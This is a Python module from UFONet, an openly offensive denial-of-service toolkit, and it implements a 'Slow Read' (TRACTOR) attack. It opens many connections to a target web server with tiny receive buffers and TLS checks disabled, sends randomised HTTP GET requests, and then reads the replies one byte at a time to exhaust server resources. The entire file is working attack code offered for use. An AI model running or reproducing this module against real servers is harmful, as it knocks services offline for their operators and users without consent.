#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core._target import target_host_port
import socket, ssl, time, random, sys
from urllib.parse import urlparse
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip, random_public_ip

# UFONet Slow Read (TRACTOR) - LORIS-style but reading the response 1 byte at a time
# holds the TCP window open by advertising a tiny receive window
def tractorize(host, port, rounds, hold=30, cfg=None):
    if cfg is None:
        cfg = AttackConfig()
    n=0
    use_tls = (port == 443)
    ctx = None
    if use_tls:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    socks = []
    try:
        for i in range(int(rounds)):
            n += 1
            cfg.pace()
            try:
                raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 256)
                raw.settimeout(cfg.connect_timeout(10))
                raw.connect((host, port))
                if use_tls:
                    sock = ctx.wrap_socket(raw, server_hostname=host)
                else:
                    sock = raw
                headers = cfg.headers({'Accept': '*/*', 'Connection': 'keep-alive', 'Range': 'bytes=0-1'})
                if 'User-Agent' not in headers:
                    headers['User-Agent'] = 'Mozilla/5.0 UFONet-TRACTOR'
                if 'Host' not in headers:
                    headers['Host'] = host
                req = ("GET /?_=" + str(random.randint(1, 10**9)) + " HTTP/1.1\r\n"
                       + "".join(name + ": " + value + "\r\n" for name, value in headers.items())
                       + "\r\n")
                sock.sendall(req.encode('utf-8'))
                socks.append(sock)
                print("[Info] [AI] [TRACTOR] 'tractor beam' ["+str(n)+"] -> [CONNECTED!]")
            except Exception as e:
                print("[Error] [AI] [TRACTOR] Failed beam ["+str(n)+"]: " + type(e).__name__)
        deadline = time.time() + hold
        while time.time() < deadline and socks:
            for s in list(socks):
                try:
                    chunk = s.recv(1)
                    if not chunk:
                        socks.remove(s)
                        try: s.close()
                        except Exception: pass
                except socket.timeout:
                    continue
                except Exception:
                    socks.remove(s)
                    try: s.close()
                    except Exception: pass
            time.sleep(2)
    finally:
        for s in socks:
            try: s.close()
            except Exception: pass

class SLOWREAD(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] Slow Read (TRACTOR) is ready to fire: [", rounds, "beams ]")
        target, port = target_host_port(target)
        if '/' in target:
            target = target.split('/', 1)[0]
        if ':' in target:
            target, _p = target.rsplit(':', 1)
            try:
                port = int(_p)
            except Exception:
                pass
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Info] [AI] [TRACTOR] " + str(_gate) + " -> [Aborting!]")
            return
        tractorize(ip, port, rounds, cfg=cfg)
